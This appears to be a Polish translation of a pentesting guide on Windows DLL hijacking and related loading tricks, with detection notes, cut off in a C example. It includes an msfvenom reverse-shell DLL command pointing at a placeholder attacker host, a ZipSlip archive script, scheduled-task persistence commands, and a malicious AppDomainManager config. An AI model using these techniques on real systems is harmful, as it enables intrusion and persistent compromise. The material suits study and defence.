# <span class="translation-source-anchor" id="dll-hijacking"></span>Przechwytywanie bibliotek DLL

{{#include ../../../banners/hacktricks-training.md}}


## <span class="translation-source-anchor" id="basic-information"></span>Podstawowe informacje

Przechwytywanie bibliotek DLL polega na nakłonieniu zaufanej aplikacji do załadowania złośliwej biblioteki DLL. Termin ten obejmuje kilka taktyk, takich jak **podszywanie się pod biblioteki DLL, wstrzykiwanie i ładowanie boczne**. Stosuje się je głównie do wykonywania kodu i zapewniania trwałości, a rzadziej do eskalacji uprawnień. Mimo że w tym miejscu skupiamy się na eskalacji, metoda przechwytywania pozostaje taka sama niezależnie od celu.

### <span class="translation-source-anchor" id="common-techniques"></span>Typowe techniki

Przechwytywanie bibliotek DLL można przeprowadzić na kilka sposobów, a skuteczność każdego z nich zależy od strategii ładowania bibliotek DLL przez aplikację:<sup>[[4]](#references)</sup>

1. **Zastępowanie bibliotek DLL**: zastąpienie oryginalnej biblioteki DLL złośliwą, opcjonalnie z użyciem proxy biblioteki DLL, aby zachować funkcjonalność oryginalnej biblioteki.
2. **Przechwytywanie kolejności wyszukiwania bibliotek DLL**: umieszczenie złośliwej biblioteki DLL w ścieżce wyszukiwania przed oryginalną, wykorzystując kolejność wyszukiwania stosowaną przez aplikację.
3. **Przechwytywanie nieistniejącej biblioteki DLL**: utworzenie złośliwej biblioteki DLL, którą aplikacja załaduje, uznając ją za wymaganą, lecz nieistniejącą bibliotekę.
4. **Przekierowanie bibliotek DLL**: modyfikowanie parametrów wyszukiwania, takich jak `%PATH%` lub pliki `.exe.manifest` / `.exe.local`, aby skierować aplikację do złośliwej biblioteki DLL.
5. **Zastępowanie bibliotek DLL WinSxS**: zastąpienie oryginalnej biblioteki DLL jej złośliwym odpowiednikiem w katalogu WinSxS; metoda ta często wiąże się z ładowaniem bocznym bibliotek DLL.
6. **Przechwytywanie bibliotek DLL przy użyciu ścieżki względnej**: umieszczenie złośliwej biblioteki DLL w kontrolowanym przez użytkownika katalogu wraz ze skopiowaną aplikacją, podobnie jak w technikach wykonywania za pośrednictwem pliku binarnego.

Aplikacja może również korzystać z **własnego modułu ładującego biblioteki DLL**. Proces z podwyższonymi uprawnieniami może przeszukiwać katalog podrzędny, taki jak `Libraries` lub `Plugins`, i przekazywać wybraną bibliotekę DLL do procesu pomocniczego, niezależnie od standardowej kolejności wyszukiwania bibliotek DLL w systemie Windows. Jeśli inne konto może tworzyć pliki w tym konkretnym katalogu, potraktuj to jako trop do dalszej analizy: sprawdź tożsamość procesu, efektywną listę ACL katalogu, regułę wyboru pliku oraz możliwość uruchomienia operacji ładowania. Możliwość zapisu do katalogu znajdującego się obok pliku wykonywalnego nie dowodzi, że proces ładuje z niego biblioteki DLL.

{{#ref}}
windows-cpython-build-landmark-sys-path-hijacking.md
{{#endref}}

### <span class="translation-source-anchor" id="post-installation-pe-import-grafting"></span>Modyfikowanie importów PE po instalacji

W klasycznym ładowaniu bocznym zaufany plik PE pozostaje niezmieniony, a atakujący przejmuje rozstrzyganie nazw bibliotek DLL. **Modyfikowanie importów** polega natomiast na zmianie pliku PE, który został już załadowany przez zaufany program. Atakujący dodaje deskryptor importu oraz powiązane wpisy tabeli wyszukiwania i IAT dla kontrolowanej przez siebie biblioteki DLL. Gdy system Windows rekursywnie rozwiązuje tę zależność, mapuje dodaną bibliotekę DLL i uruchamia jej kod inicjalizacyjny w ramach skądinąd legalnego procesu. Jest to modyfikacja pliku PE na dysku, a nie to samo co zastąpienie wskaźnika funkcji w aktywnej tabeli IAT hakiem działającym w czasie wykonywania.<sup>[[31]](#references)[[32]](#references)</sup>

Zmodyfikowany plik PE może być pośrednią biblioteką DLL dostawcy, a nie plikiem wykonywalnym uruchamianym przez użytkownika lub Harmonogram zadań. Możliwy do ponownego wykorzystania łańcuch wygląda następująco:<sup>[[32]](#references)</sup>

1. Skopiuj legalny plik wykonywalny i jego zależności do katalogu kontrolowanego przez atakującego.
2. Zmodyfikuj struktury importów jednej z zależności tak, aby wskazywały na złośliwą bibliotekę DLL, zachowując oczekiwane eksporty i normalne działanie tej zależności.
3. Skonfiguruj mechanizm autostartu lub zaplanowane zadanie, aby uruchamiało legalny plik wykonywalny. Program ładujący mapuje zmodyfikowaną zależność, a następnie nowo zaimportowaną bibliotekę DLL. Informacje o wyliczaniu zadań znajdziesz w artykule [Eskalacja uprawnień za pomocą Autoruns](../privilege-escalation-with-autorun-binaries.md#scheduled-tasks).
4. Nie umieszczaj kosztownych operacji w `DllMain`; zaobserwowany program ładujący utworzył wątek roboczy i kontynuował tam odszyfrowywanie kolejnych etapów.

Różni się to od kompromitacji łańcucha dostaw po stronie dostawcy tym, że pakiet dostawcy jest czysty, a modyfikacja importów następuje po instalacji. Analizuj każdy moduł w katalogu przeznaczonym na kolejne etapy, a nie tylko plik EXE hosta: porównuj listy importów i skróty zależności z zaufaną instalacją, weryfikuj podpisy i badaj pliki binarne dostawcy uruchamiane z nieoczekiwanych lokalizacji z prawem zapisu, takich jak `C:\ProgramData`. Zaplanowane zadanie wskazujące na skopiowany program do raportowania awarii lub aktualizator w takim katalogu jest szczególnie przydatnym punktem wyjścia do dalszej analizy.<sup>[[32]](#references)</sup>


### <span class="translation-source-anchor" id="appdomainmanager-hijacking-execonfig--attacker-assembly"></span>Przejęcie AppDomainManager (`<exe>.config` + zestaw atakujący)

Klasyczny sideloading bibliotek DLL to nie jedyny sposób na skłonienie zaufanego procesu **.NET Framework** do załadowania kodu atakującego. Jeśli docelowy plik wykonywalny jest aplikacją **zarządzaną** , środowisko CLR odczytuje również **plik konfiguracji aplikacji** o nazwie odpowiadającej plikowi wykonywalnemu (na przykład `Setup.exe.config`). Plik ten może definiować niestandardowy element **AppDomainManager**. Jeśli konfiguracja wskazuje na kontrolowany przez atakującego zestaw umieszczony obok pliku EXE, środowisko CLR ładuje go **przed normalną ścieżką wykonywania kodu aplikacji** i uruchamia w zaufanym procesie.<sup>[[24]](#references)</sup>

Zgodnie ze schematem konfiguracji .NET Framework firmy Microsoft, aby użyć niestandardowego menedżera, muszą być obecne zarówno `<appDomainManagerAssembly>`, jak i `<appDomainManagerType>`.<sup>[[16]](#references)[[17]](#references)</sup>

Minimalna konfiguracja:

```xml
<configuration>
  <runtime>
    <appDomainManagerAssembly value="EvilMgr, Version=1.0.0.0, Culture=neutral, PublicKeyToken=null" />
    <appDomainManagerType value="EvilMgr.Loader" />
  </runtime>
</configuration>
```

Minimalny menedżer:

```csharp
using System; using System.Runtime.InteropServices;
public sealed class Loader : AppDomainManager {
  [DllImport("user32.dll")] static extern int MessageBox(IntPtr h, string t, string c, int m);
  public override void InitializeNewDomain(AppDomainSetup appDomainInfo) {
    MessageBox(IntPtr.Zero, "Loaded inside trusted .NET host", "AppDomain hijack", 0);
  }
}
```

Praktyczne uwagi:
- Jest to technika charakterystyczna dla **.NET Framework** . Wykorzystuje analizowanie konfiguracji przez CLR, a nie kolejność wyszukiwania bibliotek DLL w Win32.
- Host musi być rzeczywiście **zarządzanym plikiem EXE**. Szybka wstępna analiza: `sigcheck -m target.exe`, `corflags target.exe` lub sprawdzenie **nagłówka środowiska uruchomieniowego CLR** w metadanych PE.
- Nazwa pliku konfiguracji musi dokładnie odpowiadać nazwie pliku wykonywalnego (`<binary>.config`) i zazwyczaj znajduje się **obok pliku EXE**.
- Ta technika jest przydatna w przypadku **podpisanych plików binarnych firmy Microsoft lub dostawcy** , ponieważ zaufany plik EXE pozostaje nietknięty, a złośliwy zestaw zarządzany wykonuje się w tym samym procesie.
- Jeśli masz już dostęp do zapisu w katalogu instalatora lub aktualizatora, przejęcie AppDomainManager może posłużyć jako **pierwszy etap**, po którym nastąpi klasyczny sideloading biblioteki DLL lub ładowanie refleksyjne na kolejnych etapach.

### <span class="translation-source-anchor" id="signed-appdomainmanager-type-as-a-configuration-file-gadget"></span>Podpisany typ AppDomainManager jako element wykorzystujący plik konfiguracji

Typowe przejęcie AppDomainManager za pomocą konfiguracji, opisane powyżej, wskazuje na zestaw atakującego. Inna ścieżka w .NET Framework wykorzystuje **podpisany zestaw**, umieszczony obok hosta lub w innej lokalizacji, w której można go znaleźć; jego typ menedżera odczytuje dane poboczne kontrolowane przez atakującego. Atakujący nadal musi kontrolować sąsiadujący plik `.exe.config` zarządzanego hosta oraz pliki pomocnicze; podpis wybranego zestawu nie sprawia, że dane wejściowe z konfiguracji są bezpieczne. Mechanizm konfiguracji opiera się na utrwalonym działaniu AppDomainManager, natomiast opisane poniżej łączenie typów podpisanych zaobserwowano podczas analizy NetamLoader.<sup>[[16]](#references)[[17]](#references)[[35]](#references)</sup>

W tym łańcuchu konfiguracja wybiera `Microsoft.ApplicationServer.Caching.DataCacheFactoryConfiguration` z `Microsoft.HostIntegration.Connectors`. Podczas inicjalizacji szuka pliku `fabric.config` w katalogu aplikacji. Wpis `customType` wskazuje `System.Resources.ResXResourceSet` i podaje `Resources.resx` jako argument konstruktora, kierując wykonanie do parsera zasobów bez konieczności dostarczania biblioteki DLL menedżera przygotowanej przez atakującego. Wymaga to, aby powiązana z AppFabric podpisana biblioteka zestawu i wskazane klasy platformy .NET zostały odnalezione w systemie docelowym; nie jest to uniwersalna właściwość dowolnego pliku EXE zarządzanego przez środowisko .NET.<sup>[[35]](#references)</sup> Skonfigurowany AppDomainManager wymaga również aplikacji z pełnym zaufaniem; w przeciwnym razie środowisko CLR zgłasza wyjątek `TypeLoadException`.<sup>[[16]](#references)[[17]](#references)</sup>

```xml
<!-- in <host>.exe.config -->
<configuration>
  <runtime>
    <appDomainManagerType value="Microsoft.ApplicationServer.Caching.DataCacheFactoryConfiguration" />
    <appDomainManagerAssembly value="Microsoft.HostIntegration.Connectors, Version=1.0.0.0, Culture=neutral, PublicKeyToken=31bf3856ad364e35" />
  </runtime>
</configuration>
```

```xml
<!-- adjacent fabric.config -->
<section name="foo">
  <customType className="System.Resources.ResXResourceSet, System.Windows.Forms, Version=4.0.0.0, Culture=neutral, PublicKeyToken=b77a5c561934e089(Resources.resx)" />
</section>
```

Zawartość `Resources.resx` stanowi punkt deserializacji, a nie tylko plik danych; zobacz [RESX do BinaryFormatter i XAML](../../../pentesting-web/deserialization/basic-.net-deserialization-objectdataprovider-gadgets-expandedwrapper-and-json.net.md#resx-resource-parsing-to-binaryformatter-and-xaml). Na opisanym etapie moduł ładujący XAML wyprowadzał również klucz AES z hasha SHA-256 **pełnego wiersza poleceń hosta zapisanego małymi literami** i używał pierwszych 16 bajtów zdekodowanego bloku danych jako wektora IV. Ponowne odtworzenie plików z innym wierszem poleceń powoduje więc niepowodzenie deszyfrowania, zanim zostanie załadowany kolejny plik XAML.<sup>[[35]](#references)</sup>

### <span class="translation-source-anchor" id="appdomainmanager-as-a-downloader--scheduled-task-bootstrap"></span>AppDomainManager jako moduł pobierający i mechanizm uruchamiania zadań zaplanowanych

Praktyczny schemat włamania polega na połączeniu zaufanego pliku EXE zarządzanego przez .NET zarówno ze złośliwym plikiem `*.config`, jak i ze złośliwą biblioteką DLL AppDomainManager, która pełni wyłącznie funkcję **niewielkiego modułu startowego**:<sup>[[25]](#references)</sup>

1. Użytkownik uruchamia podpisany instalator lub aktualizator .NET z wiarygodnej lokalizacji, takiej jak `%USERPROFILE%\Downloads`.
2. Przyległy plik konfiguracyjny powoduje, że CLR ładuje bibliotekę atakującego **przed** rozpoczęciem działania logiki legalnej aplikacji.
3. Złośliwy menedżer sprawdza **ścieżkę** (na przykład kontynuuje działanie tylko wtedy, gdy hostujący plik EXE jest uruchomiony z folderu `Downloads`, a drugi etap działa wyłącznie z `%LOCALAPPDATA%`).
4. Jeśli kontrola przejdzie pomyślnie, pobiera właściwy ładunek do lokalizacji zapisywalnej przez użytkownika, takiej jak `%LOCALAPPDATA%\PerfWatson2.exe`, i ustanawia trwałość za pomocą zadania zaplanowanego.

Dlaczego ten wariant jest istotny:
- Podpisany plik hosta EXE pozostaje niezmieniony, dlatego analiza wstępna oparta wyłącznie na hashu głównego pliku binarnego może nie wykryć włamania.
- Prosta **analiza antyanalityczna oparta na ścieżce** jest powszechna: przeniesienie zestawu ZIP/EXE/DLL na Pulpit, do folderu Temp lub do ścieżki piaskownicy może celowo przerwać łańcuch.
- Biblioteka DLL AppDomainManager pierwszego etapu może pozostać niewielka i dyskretna, podczas gdy właściwy implant zostanie pobrany później.

Minimalny przykład mechanizmu trwałości często spotykany w tym schemacie:

```cmd
schtasks /create /tn "GoogleUpdaterTaskSystem140.0.7272.0" /sc onlogon /tr "%LOCALAPPDATA%\PerfWatson2.exe" /rl highest /f
```

Notes:
- ` /rl highest` oznacza **najwyższy dostępny poziom** dla danego użytkownika/sesji; samo w sobie nie gwarantuje eskalacji do poziomu SYSTEM.
- Technikę tę często trafniej klasyfikuje się jako **uruchamianie/trwałość przez nadużycie konfiguracji .NET** niż jako klasyczne przejęcie kolejności wyszukiwania brakującej biblioteki DLL, choć operatorzy często łączą obie metody.

Punkty kontrolne do wykrywania:
- Podpisane pliki wykonywalne .NET uruchamiane ze **ścieżek rozpakowywania archiwów ZIP**, folderu `Downloads`, `%TEMP%` lub innych folderów zapisywalnych przez użytkownika, z **umieszczonym w tym samym katalogu** `<exe>.config`.
- Nowe zaplanowane zadania, których akcja wskazuje na `%LOCALAPPDATA%`, `%APPDATA%` lub `Downloads`, a których nazwy naśladują aktualizatory przeglądarek lub dostawców oprogramowania.
- Krótkotrwałe procesy zarządzanego bootstrappera, które natychmiast pobierają kolejny plik EXE, a następnie uruchamiają `schtasks.exe`.
- Próbki, które kończą działanie przedwcześnie, jeśli ścieżka pliku wykonywalnego nie odpowiada oczekiwanemu katalogowi profilu użytkownika.

### <span class="translation-source-anchor" id="hijacking-an-existing-scheduled-task-to-relaunch-the-sideload-chain"></span>Przejęcie istniejącego zaplanowanego zadania w celu ponownego uruchomienia łańcucha sideloadingu

Aby wykryć mechanizmy utrzymywania dostępu, nie szukaj wyłącznie **tworzenia nowego zadania**. Niektóre grupy intruzów czekają, aż legalny instalator utworzy **zwykłe zadanie aktualizatora** , a następnie **zmieniają akcję zadania** , tak aby istniejąca nazwa, autor i wyzwalacz nadal wyglądały dla obrońców znajomo.

Możliwy do ponownego wykorzystania przepływ pracy:
1. Zainstaluj/uruchom legalne oprogramowanie i ustal, jakie zadanie zwykle tworzy.
2. Wyeksportuj plik XML zadania i zanotuj bieżące wartości `<Exec><Command>` / `<Arguments>`.<sup>[[23]](#references)</sup>
3. Zmień wyłącznie akcję, tak aby zadanie uruchamiało **zaufany plik EXE hosta** z katalogu pośredniego, w którym użytkownik może zapisywać pliki; plik ten następnie ładuje właściwy payload przez sideloading lub AppDomain.
4. Ponownie zarejestruj zadanie pod tą samą nazwą zamiast tworzyć nowy, oczywisty artefakt utrzymywania dostępu.

```cmd
schtasks /query /tn "<TaskName>" /xml > task.xml
:: edit the <Exec><Command> and optional <Arguments> nodes
schtasks /create /tn "<TaskName>" /xml task.xml /f
```

Dlaczego trudniej je wykryć:
- Nazwa zadania nadal może wyglądać wiarygodnie (na przykład jak nazwa aktualizatora dostawcy).
- Uruchamia je **usługa Harmonogram zadań** , więc walidacja procesu nadrzędnego/przodków często wskazuje oczekiwany łańcuch uruchamiania przez harmonogram, a nie `explorer.exe`.
- Zespoły DFIR, które szukają wyłącznie **nowych nazw zadań** , mogą przeoczyć zadanie, które było już zarejestrowane, ale którego akcja wskazuje teraz na `%LOCALAPPDATA%`, `%APPDATA%` lub inną ścieżkę kontrolowaną przez atakującego.

Szybkie kierunki poszukiwań:
- `schtasks /query /fo LIST /v | findstr /i "TaskName Task To Run"`
- `Get-ScheduledTask | % { [pscustomobject]@{TaskName=$_.TaskName; TaskPath=$_.TaskPath; Exec=($_.Actions | % Execute)} }`
- Porównaj pliki XML `C:\Windows\System32\Tasks\*` i metadane `HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Schedule\TaskCache\Tree\*` z danymi bazowymi.
- Generuj alert, gdy **zadanie aktualizatora o nazwie sugerującej dostawcę** jest wykonywane z **katalogów, w których użytkownik może zapisywać pliki** lub uruchamia plik EXE .NET z plikiem `*.config` znajdującym się w tym samym katalogu.

> [!TIP]
> Aby zapoznać się ze szczegółowym łańcuchem, który łączy staging HTML, konfiguracje AES-CTR i implanty .NET z DLL sideloadingiem, przejrzyj poniższy przepływ pracy.

{{#ref}}
advanced-html-staged-dll-sideloading.md
{{#endref}}

### <span class="translation-source-anchor" id="binding-a-side-loaded-stage-to-the-service-command-line"></span>Powiązanie etapu załadowanego przez sideloading z wierszem polecenia usługi

Załadowanie DLL przez sideloading może wymagać czegoś więcej niż oczekiwana nazwa pliku EXE hosta i DLL. Firma Mandiant opisała program ładujący, który uzależnia odszyfrowanie payloadu od argumentu wiersza polecenia i nazwy pliku wykonywalnego hosta.<sup>[[33]](#references)</sup> W późniejszym łańcuchu opartym na usłudze skopiowany legalny host załadował sąsiedni plik `mscoree.dll`, który eksportował `LockClrVersion` i odszyfrowywał osadzony etap dopiero po wyprowadzeniu klucza AES-128 z argumentu usługi oraz nazwy bazowej pliku wykonywalnego hosta. Każde wejście skracano lub dopełniano bajtami NUL do 16 bajtów; klucz bajt po bajcie miał postać `argument XOR embedded_key XOR executable_basename`, po czym payload odszyfrowywano za pomocą AES-CBC bez dopełniania. Zmiana nazwy hosta lub uruchomienie go bez oczekiwanego argumentu zmienia klucz i uniemożliwia odszyfrowanie tego etapu, nawet jeśli DLL nadal się ładuje. Zachowaj dokładny argument wiersza poleceń i nazwę bazową podczas odtwarzania lub analizowania tego wariantu.<sup>[[34]](#references)</sup>

To **bramka ładunku nałożona na standardowe ładowanie boczne bibliotek DLL**, a nie nowa reguła kolejności wyszukiwania bibliotek DLL ani samodzielny mechanizm eskalacji uprawnień. Poziom uprawnień wynikowy zależy od kontekstu zabezpieczeń usługi. [Przepływ pracy C2 wykorzystujący problem/plik GitHub](../../../generic-methodologies-and-resources/github-issues-and-repository-files-c2.md) opisuje osobno późniejszy mechanizm transportu.<sup>[[34]](#references)</sup>

## <span class="translation-source-anchor" id="finding-missing-dlls"></span>Znajdowanie brakujących bibliotek DLL

Najczęstszym sposobem znajdowania brakujących bibliotek DLL w systemie jest uruchomienie [Procmon](https://docs.microsoft.com/en-us/sysinternals/downloads/procmon) z pakietu Sysinternals i **ustawienie** **dwóch następujących filtrów**:

![Typowe techniki — znajdowanie brakujących bibliotek DLL: Najczęstszym sposobem znajdowania brakujących bibliotek DLL w systemie jest uruchomienie Procmon z pakietu Sysinternals i ustawienie dwóch następujących filtrów](<../../../images/image (961).png>)

![Typowe techniki — znajdowanie brakujących bibliotek DLL: Najczęstszym sposobem znajdowania brakujących bibliotek DLL w systemie jest uruchomienie Procmon z pakietu Sysinternals i ustawienie dwóch następujących filtrów](<../../../images/image (230).png>)

i wyświetlanie tylko **aktywności systemu plików**:

![Typowe techniki — znajdowanie brakujących bibliotek DLL: i wyświetlanie tylko aktywności systemu plików](<../../../images/image (153).png>)

Jeśli szukasz **ogólnie brakujących bibliotek DLL** , **pozostaw** to uruchomione przez kilka **sekund**.\
Jeśli szukasz **brakującej biblioteki DLL w konkretnym pliku wykonywalnym**, ustaw kolejny filtr, na przykład **"Nazwa procesu" "zawiera" `<exec name>`**, uruchom go i zatrzymaj rejestrowanie zdarzeń.<sup>[[9]](#references)</sup>

## <span class="translation-source-anchor" id="exploiting-missing-dlls"></span>Wykorzystywanie brakujących bibliotek DLL

Aby eskalować uprawnienia, poszukaj **biblioteki DLL, którą próbuje załadować uprzywilejowany proces** z lokalizacji, do której możesz zapisywać. Może się tak zdarzyć, gdy kontrolujesz katalog przeszukiwany przed katalogiem zawierającym prawidłową bibliotekę DLL albo gdy żądana biblioteka DLL nie istnieje, a Ty możesz zapisywać w jednym z przeszukiwanych katalogów.

### <span class="translation-source-anchor" id="dll-search-order"></span>Kolejność wyszukiwania bibliotek DLL

**W** [**dokumentacji Microsoft**](https://docs.microsoft.com/en-us/windows/win32/dlls/dynamic-link-library-search-order#factors-that-affect-searching) **można znaleźć szczegółowy opis sposobu ładowania bibliotek DLL.**

**Aplikacje systemu Windows** wyszukują biblioteki DLL, korzystając z zestawu **wstępnie zdefiniowanych ścieżek wyszukiwania**, zgodnie z określoną kolejnością. Do przejęcia biblioteki DLL dochodzi, gdy złośliwa biblioteka DLL zostanie umieszczona w jednym z tych katalogów w taki sposób, aby załadowała się przed oryginalną biblioteką DLL. Aby temu zapobiec, należy zadbać o to, by aplikacja używała ścieżek bezwzględnych przy wskazywaniu wymaganych bibliotek DLL.

Poniżej przedstawiono **kolejność wyszukiwania bibliotek DLL w systemach 32-bitowych** :

1. Katalog, z którego załadowano aplikację.
2. Katalog systemowy. Użyj funkcji [**GetSystemDirectory**](https://docs.microsoft.com/en-us/windows/desktop/api/sysinfoapi/nf-sysinfoapi-getsystemdirectorya), aby uzyskać ścieżkę do tego katalogu.(_C:\Windows\System32_)
3. Katalog systemowy 16-bitowy. Nie ma funkcji, która zwraca ścieżkę do tego katalogu, ale jest on przeszukiwany. (_C:\Windows\System_)
4. Katalog systemu Windows. Użyj funkcji [**GetWindowsDirectory**](https://docs.microsoft.com/en-us/windows/desktop/api/sysinfoapi/nf-sysinfoapi-getwindowsdirectorya), aby uzyskać ścieżkę do tego katalogu.
   1. (_C:\Windows_)
5. Bieżący katalog.
6. Katalogi wymienione w zmiennej środowiskowej PATH. Pamiętaj, że nie obejmuje to ścieżki dla poszczególnych aplikacji określonej przez klucz rejestru **App Paths** . Klucz **App Paths** nie jest używany podczas obliczania ścieżki wyszukiwania bibliotek DLL.

To **domyślna** kolejność wyszukiwania przy włączonej opcji **SafeDllSearchMode** . Po jej wyłączeniu bieżący katalog przesuwa się na drugie miejsce. Aby wyłączyć tę funkcję, utwórz wartość rejestru **HKEY_LOCAL_MACHINE\System\CurrentControlSet\Control\Session Manager**\\**SafeDllSearchMode** i ustaw ją na 0 (domyślnie jest włączona).

Jeśli funkcja [**LoadLibraryEx**](https://docs.microsoft.com/en-us/windows/desktop/api/LibLoaderAPI/nf-libloaderapi-loadlibraryexa) zostanie wywołana z parametrem **LOAD_WITH_ALTERED_SEARCH_PATH** , wyszukiwanie rozpocznie się w katalogu modułu wykonywalnego, który ładuje funkcja **LoadLibraryEx** .

Bibliotekę DLL można też załadować, podając ścieżkę bezwzględną, a nie nazwę. W takim przypadku system Windows szuka samej biblioteki DLL wyłącznie we wskazanej lokalizacji; zależności żądane na podstawie nazw nadal podlegają odpowiedniej kolejności wyszukiwania.

Istnieją też inne sposoby modyfikowania kolejności wyszukiwania, ale nie będę ich tutaj omawiać.

### <span class="translation-source-anchor" id="chaining-an-arbitrary-file-write-into-a-missing-dll-hijack"></span>Łączenie dowolnego zapisu pliku z przejęciem ładowania brakującej biblioteki DLL

**Powiązana technika:** [przełączanie punktu montowania sterowane oplockiem w celu obejścia uprzywilejowanego procesu naprawczego](../kernel-race-condition-object-manager-slowdown.md#applied-chain-oplock-gated-mount-point-switch-against-privileged-remediation).

1. Użyj filtrów **ProcMon** (`Process Name` = docelowy plik EXE, `Path` kończy się na `.dll`, `Result` = `NAME NOT FOUND`), aby zebrać nazwy bibliotek DLL, których proces szuka, ale nie może znaleźć.<sup>[[14]](#references)</sup>
2. Jeśli plik binarny jest uruchamiany **zgodnie z harmonogramem/jako usługa**, umieszczenie biblioteki DLL o jednej z tych nazw w **katalogu aplikacji** (pozycja nr 1 w kolejności wyszukiwania) spowoduje jej załadowanie przy następnym uruchomieniu. W jednym przypadku skanera .NET proces szukał pliku `hostfxr.dll` w lokalizacji `C:\samples\app\`, zanim załadował oryginalną kopię z `C:\Program Files\dotnet\fxr\...`.
3. Utwórz bibliotekę DLL z ładunkiem (np. odwrotną powłoką) i dowolnym eksportem: `msfvenom -p windows/x64/shell_reverse_tcp LHOST=<attacker_ip> LPORT=443 -f dll -o hostfxr.dll`.
4. Jeśli dysponujesz prymitywem **dowolnego zapisu w stylu ZipSlip**, przygotuj archiwum ZIP, którego wpis wydostanie się poza katalog rozpakowywania, tak aby biblioteka DLL trafiła do folderu aplikacji:

```python
import zipfile
with zipfile.ZipFile("slip-shell.zip", "w") as z:
    z.writestr("../app/hostfxr.dll", open("hostfxr.dll","rb").read())
```

5. Dostarcz archiwum do monitorowanej skrzynki odbiorczej lub udziału; gdy zaplanowane zadanie ponownie uruchomi proces, załaduje on złośliwą bibliotekę DLL i wykona Twój kod jako konto usługi.

### <span class="translation-source-anchor" id="configuration-driven-placement-into-a-dll-side-load-directory"></span>Umieszczanie plików w katalogu bocznego ładowania DLL na podstawie konfiguracji

Zdalnie pobierana **konfiguracja zasobów**, a nie tylko manifest aktualizacji pliku wykonywalnego, może określać, gdzie klient zapisuje pobrane pliki. W wydaniach programu Sogou Input Method dla systemu Windows sprzed wersji 16.10 polecenie `SGTool.exe --appid=scdreg -update` pobierało przez HTTP konfigurację ikon słowników firmowych. Odpowiedź była szyfrowana algorytmem AES-256-CBC z użyciem klucza i wektora IV osadzonych w pliku `SGTool.exe`, więc szyfrowanie nie uwierzytelniało serwera. Atakujący kontrolujący rozwiązywanie nazw DNS lub odpowiedź HTTP mógł dostarczyć zmienioną, zaszyfrowaną konfigurację. Można było jednocześnie zmienić adresy URL pobierania, odpowiadające im wartości `md5` oraz pola docelowe `icon`; suma kontrolna weryfikowała pliki wybrane przez atakującego, a nie ich pochodzenie od dostawcy.<sup>[[36]](#references)</sup>

Prześledź ciąg **pole konfiguracji → zapisany plik → wyzwalacz wykonania**. W tym przypadku sfałszowane wpisy ikon zapisywały podpisany plik wykonywalny jako `\SogouInput\Components\SogouComMgr.exe`, a bibliotekę DLL jako `\SogouInput\Components\libcef.dll`. Późniejsza instalacja lub uruchomienie komponentu uruchomiło podmieniony menedżer, który załadował sąsiednią bibliotekę DLL. Alternatywnie, legalny menedżer mógł uruchomić przygotowany pomocniczy plik wykonywalny z wersjonowanego katalogu `\Components\biz_center\<version_number>\`, obsługując `-invoke BizCenterComBundle BizCenterCom`; pomocnik załadował następnie sąsiednią bibliotekę DLL. Tych ścieżek nie można wykorzystać jednocześnie: pierwsza zastępuje menedżer potrzebny w drugiej. Obie mogą zakłócić działanie aplikacji, a nowa wersja komponentu może ominąć przygotowany katalog wersjonowany. Wykonanie odbywa się w kontekście komponentu, nie zaś z natury rzeczy z podwyższonymi uprawnieniami. Informacje o powiązanej granicy niezaufanych metadanych/sum kontrolnych znajdziesz w sekcji [przejęcie kontroli nad autoaktualizatorem](../abusing-auto-updaters-and-ipc.md#2-hijacking-the-update-channel-to-run-code-as-system).<sup>[[36]](#references)</sup>

### <span class="translation-source-anchor" id="forcing-sideloading-via-rtl_user_process_parametersdllpath"></span>Wymuszanie ładowania bocznego za pomocą RTL_USER_PROCESS_PARAMETERS.DllPath

Zaawansowanym sposobem deterministycznego wpływania na ścieżkę wyszukiwania bibliotek DLL nowo tworzonego procesu jest ustawienie pola DllPath w RTL_USER_PROCESS_PARAMETERS podczas tworzenia procesu za pomocą natywnych interfejsów API ntdll. Podając tutaj katalog kontrolowany przez atakującego, można zmusić proces docelowy, który rozwiązuje nazwę importowanej biblioteki DLL (bez ścieżki bezwzględnej i bez bezpiecznych flag ładowania), do załadowania złośliwej biblioteki DLL z tego katalogu.

Kluczowa idea
- Utwórz parametry procesu za pomocą RtlCreateProcessParametersEx i podaj niestandardową wartość DllPath wskazującą kontrolowany przez Ciebie folder (np. katalog, w którym znajduje się dropper lub unpacker).
- Utwórz proces za pomocą RtlCreateUserProcess. Gdy plik binarny procesu docelowego będzie wyszukiwać bibliotekę DLL po nazwie, moduł ładujący uwzględni podaną wartość DllPath podczas wyszukiwania, umożliwiając niezawodne ładowanie boczne nawet wtedy, gdy złośliwa biblioteka DLL nie znajduje się w tym samym katalogu co docelowy plik EXE.

Notes/limitations
- Ma to wpływ na tworzony proces potomny; różni się to od SetDllDirectory, które wpływa tylko na bieżący proces.
- Proces docelowy musi importować bibliotekę DLL lub ładować ją za pomocą LoadLibrary, podając nazwę (bez ścieżki bezwzględnej i bez użycia LOAD_LIBRARY_SEARCH_SYSTEM32/SetDefaultDllDirectories).
- Nie można przejąć kontroli nad bibliotekami KnownDLLs ani ścieżkami bezwzględnymi zapisanymi na stałe. Eksporty przekazywane dalej i SxS mogą zmienić kolejność wyszukiwania.

Minimalny przykład w C (ntdll, ciągi szerokoznakowe, uproszczona obsługa błędów):

<details>
<summary>Pełny przykład w C: wymuszanie ładowania bocznego biblioteki DLL za pomocą RTL_USER_PROCESS_PARAMETERS.DllPath</summary>

```c
#include <windows.h>
#include <winternl.h>
#pragma comment(lib, "ntdll.lib")

// Prototype (not in winternl.h in older SDKs)
typedef NTSTATUS (NTAPI *RtlCreateProcessParametersEx_t)(
    PRTL_USER_PROCESS_PARAMETERS *pProcessParameters,
    PUNICODE_STRING ImagePathName,
    PUNICODE_STRING DllPath,
    PUNICODE_STRING CurrentDirectory,
    PUNICODE_STRING CommandLine,
    PVOID Environment,
    PUNICODE_STRING WindowTitle,
    PUNICODE_STRING DesktopInfo,
    PUNICODE_STRING ShellInfo,
    PUNICODE_STRING RuntimeData,
    ULONG Flags
);

typedef NTSTATUS (NTAPI *RtlCreateUserProcess_t)(
    PUNICODE_STRING NtImagePathName,
    ULONG Attributes,
    PRTL_USER_PROCESS_PARAMETERS ProcessParameters,
    PSECURITY_DESCRIPTOR ProcessSecurityDescriptor,
    PSECURITY_DESCRIPTOR ThreadSecurityDescriptor,
    HANDLE ParentProcess,
    BOOLEAN InheritHandles,
    HANDLE DebugPort,
    HANDLE ExceptionPort,
    PRTL_USER_PROCESS_INFORMATION ProcessInformation
);

static void DirFromModule(HMODULE h, wchar_t *out, DWORD cch) {
    DWORD n = GetModuleFileNameW(h, out, cch);
